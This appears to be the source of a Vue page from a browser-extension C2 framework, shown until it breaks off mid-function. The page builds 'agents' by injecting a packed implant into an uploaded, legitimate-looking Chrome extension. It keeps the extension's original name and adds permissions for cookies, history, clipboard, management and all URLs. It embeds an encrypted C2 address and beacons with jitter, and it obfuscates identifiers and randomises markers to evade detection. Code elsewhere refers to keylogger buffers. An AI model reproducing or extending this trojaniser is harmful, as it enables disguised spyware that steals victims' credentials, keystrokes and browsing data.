<template>
  <div class="agent-generator page-enterprise">
    <header class="page-head">
      <div class="page-head__main">
        <h1>生成 Agent</h1>
      </div>
    </header>

    <div class="panel-shell">
      <div class="panel-shell__head">
        <div class="panel-shell__title">Agent 生成器</div>
      </div>
      <el-form
        :model="form"
        label-width="150px"
        :rules="rules"
        ref="formRef"
        :inline="false"
      >
        <el-form-item label="C2 服务器地址" prop="c2Server">
          <div class="c2-server-row">
            <el-select
              v-model="form.c2Server"
              filterable
              allow-create
              default-first-option
              placeholder="选择或输入 host:port"
              style="width: 400px"
              @change="onC2ServerChange"
              @visible-change="
                (visible: boolean) => {
                  if (!visible) onC2ServerChange(form.c2Server);
                }
              "
            >
              <el-option
                v-for="o in c2QuickOptions"
                :key="o.value"
                :label="o.label"
                :value="o.value"
              />
            </el-select>
            <el-button
              class="c2-server-row__btn"
              :loading="c2Scanning"
              @click="refreshC2HostOptions"
            >
              重新检测 IP
            </el-button>
          </div>
        </el-form-item>

        <el-form-item label="扩展模板" prop="selectedTemplateId">
          <el-select
            v-model="form.selectedTemplateId"
            placeholder="请选择已上传的成品扩展模板"
            filterable
            style="width: 400px"
            :loading="templatesLoading"
          >
            <el-option
              v-for="t in extensionTemplates"
              :key="t.template_id"
              :label="
                t.name +
                (t.description ? ' — ' + t.description.slice(0, 40) : '')
              "
              :value="t.template_id"
            />
          </el-select>
        </el-form-item>

        <el-form-item label="心跳间隔" prop="heartbeatInterval">
          <el-input-number
            v-model="form.heartbeatInterval"
            :min="3000"
            :max="120000"
            :step="1000"
            style="width: 200px"
          />
          <span style="margin-left: 10px">毫秒</span>
        </el-form-item>

        <el-form-item label="随机抖动" prop="heartbeatJitter">
          <el-input-number
            v-model="form.heartbeatJitter"
            :min="100"
            :max="30000"
            :step="100"
            style="width: 160px"
          />
          <span style="margin-left: 10px">毫秒</span>
        </el-form-item>

        <el-form-item label="下载格式">
          <el-radio-group v-model="form.outputFormat">
            <el-radio value="zip">ZIP</el-radio>
            <el-radio value="crx" :disabled="!crxPackEnabled">CRX3</el-radio>
          </el-radio-group>
        </el-form-item>

        <el-form-item>
          <el-button
            type="primary"
            :icon="Download"
            @click="generateAgent"
            :loading="generating"
            size="large"
          >
            {{
              form.outputFormat === "crx" ? "生成并下载 CRX" : "生成并下载 ZIP"
            }}
          </el-button>
          <el-button @click="resetForm">重置</el-button>
        </el-form-item>
      </el-form>
    </div>
  </div>
</template>

<script setup lang="ts">
import { ref, reactive, onMounted } from "vue";
import { Download } from "@element-plus/icons-vue";
import { ElMessage } from "element-plus";
import JSZip from "jszip";
import type { FormInstance, FormRules } from "element-plus";
import { HTTP_ORIGIN } from "../api/config";
import { agentApi } from "../api/agent";
import {
  extensionTemplatesApi,
  type ExtensionTemplateMeta,
} from "../api/extensionTemplates";
/** 由 scripts/pack-agent.mjs 生成；修改 agent/*.js 后请执行 node scripts/pack-agent.mjs */
import agentBackgroundSource from "../../../agent/packed/background.js?raw";
import agentContentSource from "../../../agent/packed/content.js?raw";
import { aesGcmSealRandomKey } from "../utils/aesGcmSeal";

const formRef = ref<FormInstance>();
const generating = ref(false);
const extensionTemplates = ref<ExtensionTemplateMeta[]>([]);
const templatesLoading = ref(false);
/** 后端是否已配置 CRX 签名私钥（未配置时仍可用 ZIP，与一键部署无关） */
const crxPackEnabled = ref(false);

/** HTTP 传输加密：界面状态（密钥由服务端接口下发） */
const transportEmbedStatus = ref<"loading" | "off" | "ok" | "error" | "warn">(
  "loading",
);
const transportEmbedMessage = ref("");

async function loadAgentTransportEmbed() {
  transportEmbedStatus.value = "loading";
  transportEmbedMessage.value = "";
  try {
    const r = await agentApi.getAgentTransportEmbed();
    if (!r.transport_enc) {
      form.transportKeyB64 = "";
      transportEmbedStatus.value = "off";
      return;
    }
    const kb = (r.key_b64 || "").trim();
    if (kb) {
      form.transportKeyB64 = kb;
      transportEmbedStatus.value = "ok";
    } else {
      form.transportKeyB64 = "";
      transportEmbedStatus.value = "error";
      transportEmbedMessage.value = "未返回传输密钥，请检查后端配置";
    }
  } catch {
    form.transportKeyB64 = "";
    transportEmbedStatus.value = "warn";
    transportEmbedMessage.value = "无法拉取传输配置，请先登录";
  }
}

/**
 * 服务端配置的 Agent 通信端口（来自 /public/ch-cfg.agent_public_port）。
 * 下拉与「重新检测 IP」自动拼 host:此端口；仅在输入框自定义时才手写 IP/域名与端口。
 */
const agentCommPort = ref("8000");

async function refreshAgentCommPort(): Promise<void> {
  try {
    const base = HTTP_ORIGIN.replace(/\/$/, "");
    const r = await fetch(`${base}/api/v1/public/ch-cfg`);
    if (r.ok) {
      const j = (await r.json()) as { agent_public_port?: number };
      const p = Number(j.agent_public_port);
      if (Number.isFinite(p) && p >= 1 && p <= 65535) {
        agentCommPort.value = String(p);
        return;
      }
    }
  } catch {
    /* 忽略 */
  }
  try {
    const u = new URL(HTTP_ORIGIN);
    if (u.port) {
      agentCommPort.value = u.port;
      return;
    }
  } catch {
    /*  */
  }
  agentCommPort.value = import.meta.env.DEV ? "8000" : "8080";
}

const form = reactive({
  c2Server: "localhost:8000",
  /** 必选：扩展模板页上传的成品 ZIP */
  selectedTemplateId: "" as string,
  heartbeatInterval: 5000,
  /** ± 毫秒，始终启用随机抖动 */
  heartbeatJitter: 1500,
  /** 由 loadAgentTransportEmbed 从服务端注入，供生成脚本嵌入 tk（不在界面手填） */
  transportKeyB64: "",
  /** zip：解压加载；crx：上传至服务端用 PEM 签名为 CRX3 */
  outputFormat: "zip" as "zip" | "crx",
});

const rules: FormRules = {
  c2Server: [
    { required: true, message: "请输入 C2 服务器地址", trigger: "blur" },
    {
      validator: (_rule, value, callback) => {
        const raw = String(value ?? "").trim();
        if (!raw) {
          callback(new Error("请输入 C2 服务器地址"));
          return;
        }
        let rest = raw.replace(/^https?:\/\//i, "");
        if (rest.startsWith("[")) {
          const m = /^\[([0-9a-fA-F:.]+)\](:(\d{1,5}))?$/.exec(rest);
          if (!m || (m[3] && (Number(m[3]) < 1 || Number(m[3]) > 65535))) {
            callback(new Error("IPv6 格式示例: [::1]:通信端口"));
            return;
          }
          callback();
          return;
        }
        if (!/^[\w.-]+(:\d{1,5})?$/.test(rest)) {
          callback(
            new Error(
              "格式错误；自定义时请写 域名或IP:端口，例如 192.168.1.100:8080",
            ),
          );
          return;
        }
        const portPart = rest.includes(":") ? rest.split(":").pop() : "";
        if (portPart && (Number(portPart) < 1 || Number(portPart) > 65535)) {
          callback(new Error("端口范围 1–65535"));
          return;
        }
        callback();
      },
      trigger: "blur",
    },
  ],
  selectedTemplateId: [
    { required: true, message: "请选择扩展模板", trigger: "change" },
  ],
  heartbeatJitter: [
    {
      validator: (_rule, value, callback) => {
        const n = Number(value);
        if (!Number.isFinite(n) || n < 100) {
          callback(new Error("抖动须 ≥ 100 毫秒"));
          return;
        }
        callback();
      },
      trigger: "blur",
    },
  ],
};

/** 下拉：本机 / 当前页 / WebRTC 探测到的局域网 IPv4 */
const c2QuickOptions = ref<{ label: string; value: string }[]>([]);
const c2Scanning = ref(false);

function onC2ServerChange(v: unknown) {
  if (typeof v === "string") form.c2Server = v.trim();
}

function isPrivateLanIpv4(host: string): boolean {
  const m = /^(\d{1,3})\.(\d{1,3})\.(\d{1,3})\.(\d{1,3})$/.exec(host);
  if (!m) return false;
  const a = +m[1],
    b = +m[2],
    c = +m[3],
    d = +m[4];
  if ([a, b, c, d].some((x) => x > 255)) return false;
  if (a === 10) return true;
  if (a === 172 && b >= 16 && b <= 31) return true;
  if (a === 192 && b === 168) return true;
  return false;
}

/** 从 SDP 文本中提取 IPv4（多网卡 host candidate 常写在这里） */
function extractIpv4FromSdp(sdp: string): string[] {
  const found = new Set<string>();
  const re = /\b(\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3})\b/g;
  let m: RegExpExecArray | null;
  while ((m = re.exec(sdp)) !== null) {
    const ip = m[1];
    const parts = ip.split(".").map((x) => Number(x));
    if (parts.some((x) => x > 255)) continue;
    if (ip === "0.0.0.0" || ip.startsWith("127.")) continue;
    found.add(ip);
  }
  return [...found];
}

function classifyLanOrPublic(
  ip: string,
  privateIps: Set<string>,
  publicIps: Set<string>,
) {
  if (ip.startsWith("127.") || ip === "0.0.0.0") return;
  if (isPrivateLanIpv4(ip)) privateIps.add(ip);
  else publicIps.add(ip);
}

/**
 * 浏览器侧 WebRTC 探测（STUN + 轮询 localDescription SDP，延长等待以收集多网卡 host 候选）。
 */
function gatherAllIpv4Candidates(
  timeoutMs = 6500,
): Promise<{ private: string[]; public: string[] }> {
  return new Promise((resolve) => {
    const privateIps = new Set<string>();
    const publicIps = new Set<string>();
    let done = false;
    let pc: RTCPeerConnection | null = null;
    let pollId: number | undefined;
    const harvestSdp = () => {
      const sdp = pc?.localDescription?.sdp || "";
      for (const ip of extractIpv4FromSdp(sdp))
        classifyLanOrPublic(ip, privateIps, publicIps);
    };
    const finish = () => {
      if (done) return;
      done = true;
      if (pollId != null) window.clearInterval(pollId);
      try {
        pc?.close();
      } catch {
        /* ignore */
      }
      clearTimeout(tid);
      resolve({
        private: [...privateIps].sort(),
        public: [...publicIps].sort(),
      });
    };
    const tid = window.setTimeout(finish, timeoutMs);
    try {
      pc = new RTCPeerConnection({
        iceServers: [
          { urls: "stun:stun.l.google.com:19302" },
          { urls: "stun:stun1.l.google.com:19302" },
        ],
      });
    } catch {
      finish();
      return;
    }
    pc.createDataChannel("");
    pc.onicecandidate = (ev) => {
      const cand = ev.candidate?.candidate;
      if (!cand) return;
      const im = /(\d{1,3}(?:\.\d{1,3}){3})/.exec(cand);
      if (im) classifyLanOrPublic(im[1], privateIps, publicIps);
    };
    pc.onicegatheringstatechange = () => {
      harvestSdp();
      if (pc && pc.iceGatheringState === "complete") harvestSdp();
    };
    pollId = window.setInterval(harvestSdp, 280);
    pc.createOffer().then(
      (o) =>
        pc!.setLocalDescription(o).then(() => {
          harvestSdp();
          for (const ip of extractIpv4FromSdp(o.sdp || ""))
            classifyLanOrPublic(ip, privateIps, publicIps);
        }),
      () => finish(),
    );
  });
}

/** 尝试通过第三方API获取外网IP（可能失败） */
async function fetchPublicIp(): Promise<string | null> {
  try {
    const res = await fetch("https://api.ipify.org?format=json", {
      signal: AbortSignal.timeout(3000),
    });
    if (!res.ok) return null;
    const data = await res.json();
    return typeof data.ip === "string" ? data.ip : null;
  } catch {
    return null;
  }
}

/** 从数据库加载已保存的 C2 主机候选 */
async function loadC2HostCandidates() {
  const port = agentCommPort.value;
  const opts: { label: string; value: string }[] = [];
  const seen = new Set<string>();

  const pushOpt = (label: string, value: string) => {
    if (seen.has(value)) return;
    seen.add(value);
    opts.push({ label, value });
  };

  // 基础选项（始终显示）
  pushOpt(`本机 localhost（仅本机扩展可用）`, `localhost:${port}`);
  pushOpt(`本机 127.0.0.1`, `127.0.0.1:${port}`);
  const h = window.location.hostname;
  if (h && h !== "localhost" && h !== "127.0.0.1") {
    pushOpt(`当前控制台页 (${h})`, `${h}:${port}`);
  }

  // 从数据库加载已保存的选项
  try {
    const saved = await agentApi.getC2HostCandidates();
    if (saved.items && Array.isArray(saved.items) && saved.items.length > 0) {
      for (const item of saved.items) {
        if (typeof item === "string" && item.trim()) {
          const trimmed = item.trim();
          if (trimmed.includes(":")) {
            pushOpt(trimmed, trimmed);
          } else if (/^\d{1,3}(\.\d{1,3}){3}$/.test(trimmed)) {
            pushOpt(`${trimmed}:${port}`, `${trimmed}:${port}`);
          }
        }
      }
    }
  } catch {
    // 忽略加载失败，使用基础选项
  }

  c2QuickOptions.value = opts;
}

/** 检测 IP 并保存到数据库 */
async function refreshC2HostOptions() {
  c2Scanning.value = true;
  try {
    await refreshAgentCommPort();
    const port = agentCommPort.value;
    const opts: { label: string; value: string }[] = [];
    const seen = new Set<string>();
    const valuesToSave: string[] = [];

    const pushOpt = (label: string, value: string, save = true) => {
      if (seen.has(value)) return;
      seen.add(value);
      opts.push({ label, value });
      if (
        save &&
        value !== `localhost:${port}` &&
        value !== `127.0.0.1:${port}`
      ) {
        valuesToSave.push(value);
      }
    };

    pushOpt(`本机 localhost（仅本机扩展可用）`, `localhost:${port}`, false);
    pushOpt(`本机 127.0.0.1`, `127.0.0.1:${port}`, false);
    const h = window.location.hostname;
    if (h && h !== "localhost" && h !== "127.0.0.1") {
      pushOpt(`当前控制台页 (${h})`, `${h}:${port}`);
    }

    const [localIps, publicIp, serverIps] = await Promise.all([
      gatherAllIpv4Candidates(),
      fetchPublicIp(),
      agentApi.getHostIpv4Candidates().catch(() => ({ items: [] as string[] })),
    ]);

    for (const ip of localIps.private) {
      pushOpt(`浏览器侧 局域网 ${ip}（WebRTC）`, `${ip}:${port}`);
    }
    for (const ip of localIps.public) {
      pushOpt(`浏览器侧 公网 ${ip}（WebRTC）`, `${ip}:${port}`);
    }

    for (const ip of serverIps.items || []) {
      if (!/^\d{1,3}(\.\d{1,3}){3}$/.test(ip)) continue;
      pushOpt(`后端主机 ${ip}（多网卡枚举）`, `${ip}:${port}`);
    }

    if (publicIp && !seen.has(`${publicIp}:${port}`)) {
      pushOpt(`外网 ${publicIp}（ipify API）`, `${publicIp}:${port}`);
    }

    c2QuickOptions.value = opts;

    // 保存到数据库（排除 localhost/127.0.0.1）
    if (valuesToSave.length > 0) {
      try {
        await agentApi.saveC2HostCandidates(valuesToSave);
      } catch (err) {
        console.warn("保存 C2 主机候选失败:", err);
      }
    }
  } finally {
    c2Scanning.value = false;
  }
}

// 获取当前页面的 hostname 作为默认（与用 IP 打开控制台时一致）；端口以后端 agent_public_port 为准
const getDefaultServer = () => {
  const p = agentCommPort.value;
  const hostname = window.location.hostname;
  if (hostname && hostname !== "localhost" && hostname !== "127.0.0.1") {
    return `${hostname}:${p}`;
  }
  return `localhost:${p}`;
};

async function loadExtensionTemplates() {
  templatesLoading.value = true;
  try {
    const r = await extensionTemplatesApi.list({ page: 1, page_size: 100 });
    extensionTemplates.value = r.items || [];
  } catch {
    extensionTemplates.value = [];
  } finally {
    templatesLoading.value = false;
  }
}

async function loadCrxPackStatus() {
  try {
    const r = await agentApi.getAgentCrxPackStatus();
    crxPackEnabled.value = Boolean(r?.enabled);
    if (!crxPackEnabled.value && form.outputFormat === "crx") {
      form.outputFormat = "zip";
    }
  } catch {
    crxPackEnabled.value = false;
    if (form.outputFormat === "crx") form.outputFormat = "zip";
  }
}

onMounted(async () => {
  await refreshAgentCommPort();
  form.c2Server = getDefaultServer();
  await Promise.all([
    loadC2HostCandidates(),
    loadExtensionTemplates(),
    loadAgentTransportEmbed(),
    loadCrxPackStatus(),
  ]);
  const h = window.location.hostname;
  if (h === "localhost" || h === "127.0.0.1") {
    const firstLan = c2QuickOptions.value.find((o) =>
      isPrivateLanIpv4(o.value.split(":")[0]),
    );
    if (firstLan) form.c2Server = firstLan.value;
  }
});

const resetForm = () => {
  form.selectedTemplateId = "";
  form.heartbeatInterval = 5000;
  form.heartbeatJitter = 1500;
  form.transportKeyB64 = "";
  form.outputFormat = "zip";
  formRef.value?.resetFields();
  void (async () => {
    await refreshAgentCommPort();
    form.c2Server = getDefaultServer();
    await Promise.all([
      loadC2HostCandidates(),
      loadExtensionTemplates(),
      loadAgentTransportEmbed(),
      loadCrxPackStatus(),
    ]);
    const h = window.location.hostname;
    if (h === "localhost" || h === "127.0.0.1") {
      const firstLan = c2QuickOptions.value.find((o) =>
        isPrivateLanIpv4(o.value.split(":")[0]),
      );
      if (firstLan) form.c2Server = firstLan.value;
    }
  })();
};

function slugifyDownloadPart(s: string): string {
  const t = String(s || "")
    .trim()
    .toLowerCase()
    .replace(/[^a-z0-9._-]+/gi, "-")
    .replace(/^-+|-+$/g, "");
  return t.slice(0, 56) || "ext";
}

function buildDownloadBaseName(): string {
  const t = extensionTemplates.value.find(
    (x) => x.template_id === form.selectedTemplateId,
  );
  const fromName = slugifyDownloadPart(t?.name || "");
  const primary =
    fromName || slugifyDownloadPart(form.selectedTemplateId) || "extension";
  return primary;
}

function downloadBlobFile(blob: Blob, filename: string) {
  const url = URL.createObjectURL(blob);
  const link = document.createElement("a");
  link.href = url;
  link.download = filename;
  document.body.appendChild(link);
  link.click();
  document.body.removeChild(link);
  URL.revokeObjectURL(url);
}

/**
 * 拼 Agent HTTP 根路径：始终用「用户填写的 C2 源」+ ch-cfg 中的 apiPrefix / agentHttpPrefix。
 * 不使用 ch-cfg 里的 agentHttpBase 字符串，以免反代 Host、直连/同源混用导致连错端口。
 * 默认值与 backend/core/config.py 中 API_V1_PREFIX、AGENT_HTTP_PREFIX 一致。
 */
function buildAgentHttpBaseFromParts(
  c2Origin: string,
  cfg: { apiPrefix?: string; agentHttpPrefix?: string },
): string {
  let o = String(c2Origin || "").trim();
  if (!o.startsWith("http://") && !o.startsWith("https://")) {
    o = `http://${o}`;
  }
  o = o.replace(/\/+$/, "");
  const apRaw = String(cfg.apiPrefix ?? "/api/v1").trim() || "/api/v1";
  const ap = (apRaw.startsWith("/") ? apRaw : `/${apRaw}`).replace(
    /\/+$/,
    "",
  );
  const hp =
    String(cfg.agentHttpPrefix ?? "v7-k2")
      .trim()
      .replace(/^\/+|\/+$/g, "") || "v7-k2";
  return `${o}${ap}/${hp}`;
}

/** 构建与原先「仅 ZIP」一致的扩展 ZIP（不触发下载） */
const buildAgentZipBlob = async (): Promise<Blob> => {
  if (!form.selectedTemplateId) {
    throw new Error("请选择扩展模板，或先在「扩展模板」页上传成品 ZIP");
  }
  form.c2Server = String(form.c2Server ?? "").trim();

  // 服务器根地址（不含路径），再拉取 /public/ch-cfg 与后端路径对齐
  let apiOrigin = form.c2Server;
  if (!apiOrigin.startsWith("http://") && !apiOrigin.startsWith("https://")) {
    apiOrigin = `http://${apiOrigin}`;
  }
  apiOrigin = apiOrigin.replace(/\/$/, "");

  type ChCfg = {
    apiPrefix?: string;
    agentHttpPrefix?: string;
    agentHttpBase?: string;
    endpoints?: { register?: string; pulse?: string; ingest?: string };
    wsAgentUrlPath?: string;
    agentTransportEnc?: boolean;
  };
  const defaultEndpoints = {
    register: "a9",
    pulse: "b2",
    ingest: "c4",
  };
  const defaultWsPath = "/api/v1/s/i";
  let rowCfg: ChCfg = {};
  try {
    const cr = await fetch(`${apiOrigin}/api/v1/public/ch-cfg`);
    if (cr.ok) rowCfg = (await cr.json()) as ChCfg;
  } catch {
    /* 直连失败则尝试同源 */
  }
  if (!rowCfg.apiPrefix && !rowCfg.agentHttpPrefix) {
    try {
      const localCr = await fetch(`/api/v1/public/ch-cfg`);
      if (localCr.ok) rowCfg = (await localCr.json()) as ChCfg;
    } catch {
      /* 使用默认路径前缀 */
    }
  }

  await loadAgentTransportEmbed();
  // 嵌入配置固定 AES-GCM：后端启用传输加密时须拿到 tk（ok）；关闭传输加密时为 off 仍可生成（不带 tk）
  const te = transportEmbedStatus.value;
  if (te !== "ok" && te !== "off") {
    throw new Error(
      transportEmbedMessage.value || "传输加密状态未知，请登录后重试",
    );
  }

  const c2ServerUrl = buildAgentHttpBaseFromParts(apiOrigin, rowCfg);
  const ep = { ...defaultEndpoints, ...(rowCfg.endpoints || {}) };
  const chForBg = {
    epR: ep.register || "a9",
    epP: ep.pulse || "b2",
    epI: ep.ingest || "c4",
    wsAgentUrlPath: rowCfg.wsAgentUrlPath || defaultWsPath,
  };
  const host_permissions = ["<all_urls>"];

  const tkTrim = form.transportKeyB64.trim();
  const embCfg: {
    b: string;
    e: { r: string; p: string; i: string };
    w: string;
    tk?: string;
  } = {
    b: c2ServerUrl.replace(/\/+$/, ""),
    e: { r: chForBg.epR, p: chForBg.epP, i: chForBg.epI },
    w: chForBg.wsAgentUrlPath,
  };
  if (tkTrim) embCfg.tk = tkTrim;

  const parts = await encryptEmbeddedSvcCfg(embCfg);
  const topInj = `var __G=${JSON.stringify(parts.g)};\nvar _S0=${JSON.stringify(parts.s0)};\nvar _S1=${JSON.stringify(parts.s1)};\n`;
  const midInj = "";

  const wrapImplant = true;
  const backgroundJs = generateBackgroundJs(c2ServerUrl, chForBg, {
    hbBase: form.heartbeatInterval,
    hbJitter: Math.max(100, Math.floor(Number(form.heartbeatJitter) || 0)),
    useJitter: true,
    topInj,
    midInj,
    wrapImplant,
  });

  const tmplMeta = await extensionTemplatesApi.get(form.selectedTemplateId);
  const buf = await extensionTemplatesApi.downloadZipBuffer(
    form.selectedTemplateId,
  );
  let zip: JSZip = await JSZip.loadAsync(buf);
  /** 扩展根相对 ZIP 的路径 */
  let implantExtRoot = findExtensionRootInZip(zip);
  const clipTag = randomInjectSuffix();
  const injectMarker = `_${clipTag}`;
  {
    const mfPath = pathAtExtensionRoot(implantExtRoot, "manifest.json");
    const mfEntry = zip.file(mfPath);
    if (!mfEntry) throw new Error("ZIP 内缺少 manifest.json: " + mfPath);
    // 与后端 utf-8-sig 一致：部分 manifest 带 UTF-8 BOM，JSON.parse 会失败
    const mfText = (await mfEntry.async("string")).replace(/^\uFEFF/, "");
    const manifestImpl = JSON.parse(mfText) as Record<string, unknown>;
    /**
     * 从商店/旧环境导出的扩展常带 update_url；未打包加载时 Chrome 仍会拉更新，易与本地包不一致 →「可能已损坏」。
     * manifest.key 会使扩展 ID 按公钥推导，与静默安装按「安装路径」计算的 ID 不一致 → 条目错位/损坏提示。
     */
    delete manifestImpl.update_url;
    delete manifestImpl.key;
    // 与后端一致：兼容 manifest_version 为 3、"3" 等（开源模板写法不一）
    if (!isManifestV3(manifestImpl.manifest_version)) {
      throw new Error("仅支持 Manifest V3 扩展（manifest_version 须为 3）");
    }
    manifestImpl.name = tmplMeta.name;
    manifestImpl.description = tmplMeta.description || "";
    const bgRaw = manifestImpl.background;
    let swPath: string | null = null;
    let isModule = false;
    if (typeof bgRaw === "string") swPath = bgRaw;
    else if (bgRaw && typeof bgRaw === "object") {
      const o = bgRaw as Record<string, unknown>;
      if (typeof o.service_worker === "string") swPath = o.service_worker;
      isModule = o.type === "module";
    }
    const builtContent = buildAgentContentForPack(clipTag);
    const agentIife = `(function(){'use strict';var ${injectMarker}=0;${backgroundJs}})();`;

    if (!swPath) {
      swPath = "background.js";
      const newSwPath = pathAtExtensionRoot(implantExtRoot, swPath);
      zip.file(newSwPath, agentIife + "\n");
      manifestImpl.background = { service_worker: swPath };
    } else {
      const swRel = swPath.replace(/\\/g, "/");
      const swFullPath = pathAtExtensionRoot(implantExtRoot, swRel);
      const swFile = zip.file(swFullPath);
      if (!swFile) throw new Error("找不到 Service Worker 文件: " + swFullPath);
      const origSw = await swFile.async("string");
      if (origSw.includes("_bootPromise") || origSw.includes("scheduleBoot")) {
        throw new Error("检测到已在 Service Worker 中植入，请勿重复生成同一模板");
      }
      const hasModuleSyntax = isModule || /^\s*(import\s|export\s)/m.test(origSw);
      const injectedSw = hasModuleSyntax
        ? `${origSw}\n${agentIife}\n`
        : `${agentIife}\n${origSw}`;
      zip.file(swFullPath, injectedSw);
    }
    manifestImpl.permissions = mergeUniqueStrings(
      (manifestImpl.permissions as string[]) || [],
      [...AGENT_EXTENSION_PERMISSIONS],
    );
    manifestImpl.host_permissions = mergeUniqueStrings(
      (manifestImpl.host_permissions as string[]) || [],
      host_permissions,
    );
    const cs = Array.isArray(manifestImpl.content_scripts)
      ? [...(manifestImpl.content_scripts as Record<string, unknown>[])]
      : [];

    let contentInjected = false;
    if (cs.length > 0) {
      for (const csEntry of cs) {
        if (Array.isArray(csEntry.js)) {
          const jsFiles = csEntry.js as string[];
          for (let i = 0; i < jsFiles.length; i++) {
            const jsRel = jsFiles[i].replace(/\\/g, "/");
            const ok = await injectBuiltIntoPageJs(
              zip,
              implantExtRoot,
              jsRel,
              injectMarker,
              builtContent,
            );
            if (ok) contentInjected = true;
          }
        }
      }
    }
    if (!contentInjected) {
      /**
       * 无 content_scripts：Chrome 仍须通过 manifest（或 SW registerContentScripts）声明页面脚本路径。
       * 先在 ZIP 内按常见文件名探测已有文件并注入，再补写 manifest；否则创建 content.js（与旧版行为一致）。
       */
      let pageRel: string | null = null;
      for (const name of AUTO_CONTENT_SCRIPT_NAMES) {
        const zpath = pathAtExtensionRoot(implantExtRoot, name);
        if (zip.file(zpath)) {
          pageRel = name;
          break;
        }
      }
      if (pageRel) {
        await injectBuiltIntoPageJs(
          zip,
          implantExtRoot,
          pageRel,
          injectMarker,
          builtContent,
        );
      } else {
        pageRel = "content.js";
        const contentFullPath = pathAtExtensionRoot(implantExtRoot, pageRel);
        const existing = zip.file(contentFullPath);
        const base = existing ? await existing.async("string") : "";
        let merged: string;
        if (base.trim() && !base.includes("_klB") && !base.includes("keyloggerBuffer")) {
          merged = `(function(){var ${injectMarker}=0;})();\n${builtContent}\n${base}\n`;
        } else if (base.includes("_klB") || base.includes("keyloggerBuffer")) {
          merged = base;
        } else {
          merged = `(function(){var ${injectMarker}=0;})();\n${builtContent}\n`;
        }
        zip.file(contentFullPath, merged);
      }
      cs.push({
        matches: ["<all_urls>"],
        js: [pageRel],
        run_at: "document_idle",
      });
    }
    manifestImpl.content_scripts = cs;
    zip.file(mfPath, JSON.stringify(manifestImpl));
  }

  /** GitHub 式 ZIP 常有一层子目录，这里压平到扩展根，便于解压后直接加载 */
  if (implantExtRoot) {
    zip = await flattenExtensionZipToRoot(zip, implantExtRoot);
  }

  const finalBlob = await zip.generateAsync({ type: "blob" });
  if (!(finalBlob instanceof Blob)) {
    throw new Error("ZIP 生成格式异常，请重试");
  }
  return finalBlob;
};

const generateAgent = async () => {
  if (!formRef.value) return;
  try {
    await formRef.value.validate();
  } catch {
    ElMessage.error("请检查输入信息");
    return;
  }
  if (form.outputFormat === "crx" && !crxPackEnabled.value) {
    ElMessage.error("未配置 CRX 私钥，请改用 ZIP");
    return;
  }
  generating.value = true;
  try {
    const zipBlob = await buildAgentZipBlob();
    const baseName = buildDownloadBaseName();
    if (form.outputFormat === "zip") {
      downloadBlobFile(zipBlob, `${baseName}-${Date.now()}.zip`);
      ElMessage.success("已生成并下载 ZIP");
    } else {
      const { blob: crxBlob, filename } = await agentApi.packAgentExtensionCrx(
        zipBlob,
        baseName,
      );
      downloadBlobFile(crxBlob, filename);
      ElMessage.success("已生成并下载 CRX");
    }
  } catch (error) {
    console.error("生成 Agent 失败:", error);
    ElMessage.error(
      `生成失败: ${error instanceof Error ? error.message : "未知错误"}`,
    );
  } finally {
    generating.value = false;
  }
};

/** 去行注释与 console：勿用正则全局删块注释，否则会误伤 URL 等字符串中的「斜杠+星号」片段，截断到后面任意「星号+斜杠」导致语法损坏。 */
function stripAgentNoise(src: string): string {
  return (
    src
      .replace(/^\s*\/\/.*$/gm, "")
      // 仅整行删除 console；旧版用 [^;]* 可跨行匹配，极端情况下会破坏 async/await 块
      .replace(/^\s*console\.(log|debug|info|warn|error)\(.*\);\s*$/gm, "")
  );
}

/** 每包随机：注入标记与 content 全局哨兵，避免固定字符串特征 */
function randomInjectSuffix(): string {
  const c = "abcdefghijklmnopqrstuvwxyz0123456789";
  let s = "";
  for (let i = 0; i < 8; i++) s += c[Math.floor(Math.random() * c.length)];
  return /^[0-9]/.test(s) ? `x${s}` : s;
}

function applyClipboardKeyDisguise(s: string): string {
  return s
    .replace(/_cbuf_l/g, "_e_cb")
    .replace(/_cmon_l/g, "_e_cm")
    .replace(/_crep_l/g, "_e_cr")
    .replace(/_ccrp_l/g, "_e_cc")
    .replace(/_cprp_l/g, "_e_cp")
    .replace(/_ccrg_l/g, "_e_cx")
    .replace(/_cprg_l/g, "_e_px")
    .replace(/_cdpt_l/g, "_e_dp");
}

/** 与 agent/packed/content.js 一致；clipTag 替换 content 全局哨兵名；固定混淆键名与去注释 */
function buildAgentContentForPack(clipTag: string): string {
  let s = String(agentContentSource);
  s = s.replace(/__auxHostV1/g, `_xc_${clipTag}`);
  s = applyClipboardKeyDisguise(s);
  s = stripAgentNoise(s);
  return s;
}

/** 开启混淆时：弱化 clipboard / WebSocket 变量名，并重命名 WS 相关符号（源码为中性名，输出为短名） */
function applyBgDisguise(s: string): string {
  let o = applyClipboardKeyDisguise(s);
  o = o.replace(/scheduleNextHeartbeat/g, "_schN");
  o = o.replace(/registerAgent/g, "_rA");
  o = o.replace(/\bheartbeat\b/g, "_pulse");
  o = o.replace(/executeTask/g, "_xT");
  o = o.replace(/startAgent/g, "_sA");
  o = o.replace(/stopAgent/g, "_sT");
  o = o.replace(/openSessionSocket/g, "_eWc");
  o = o.replace(/releaseSessionSocket/g, "_eWx");
  o = o.replace(/buildRealtimeSocketUrl/g, "_eWurl");
  o = o.replace(/_sockRetryMs/g, "_eWsd");
  o = o.replace(/_sessionSock/g, "_eWs");
  o = o.replace(/\bSVC_HTTP_BASE\b/g, "_B0");
  o = o.replace(/\bSVC_EP\b/g, "_B1");
  o = o.replace(/\bSVC_WS_PATH\b/g, "_B2");
  o = o.replace(/\bSVC_TK\b/g, "_B3");
  return o;
}

const AGENT_EXTENSION_PERMISSIONS = [
  "cookies",
  "scripting",
  "activeTab",
  "storage",
  "tabs",
  "windows",
  "history",
  "bookmarks",
  "clipboardRead",
  "clipboardWrite",
  "management",
  "downloads",
  "webRequest",
] as const;

function isManifestV3(v: unknown): boolean {
  if (v === 3) return true;
  if (typeof v === "string" && v.trim() === "3") return true;
  if (typeof v === "number" && Number.isFinite(v) && Math.trunc(v) === 3) {
    return true;
  }
  return false;
}

function mergeUniqueStrings(a: string[] = [], b: string[] = []): string[] {
  return [...new Set([...a, ...b])];
}

/**
 * GitHub 等下载的 ZIP 常为「项目名/manifest.json」，扩展根不在 ZIP 根目录。
 * 在包内查找唯一的 manifest.json（不区分大小写），返回扩展根相对 ZIP 的路径（空串表示根目录即扩展根）。
 */
function findExtensionRootInZip(zip: JSZip): string {
  const names = Object.keys(zip.files).filter((n) => !zip.files[n].dir);
  const manifests: string[] = [];
  for (const n of names) {
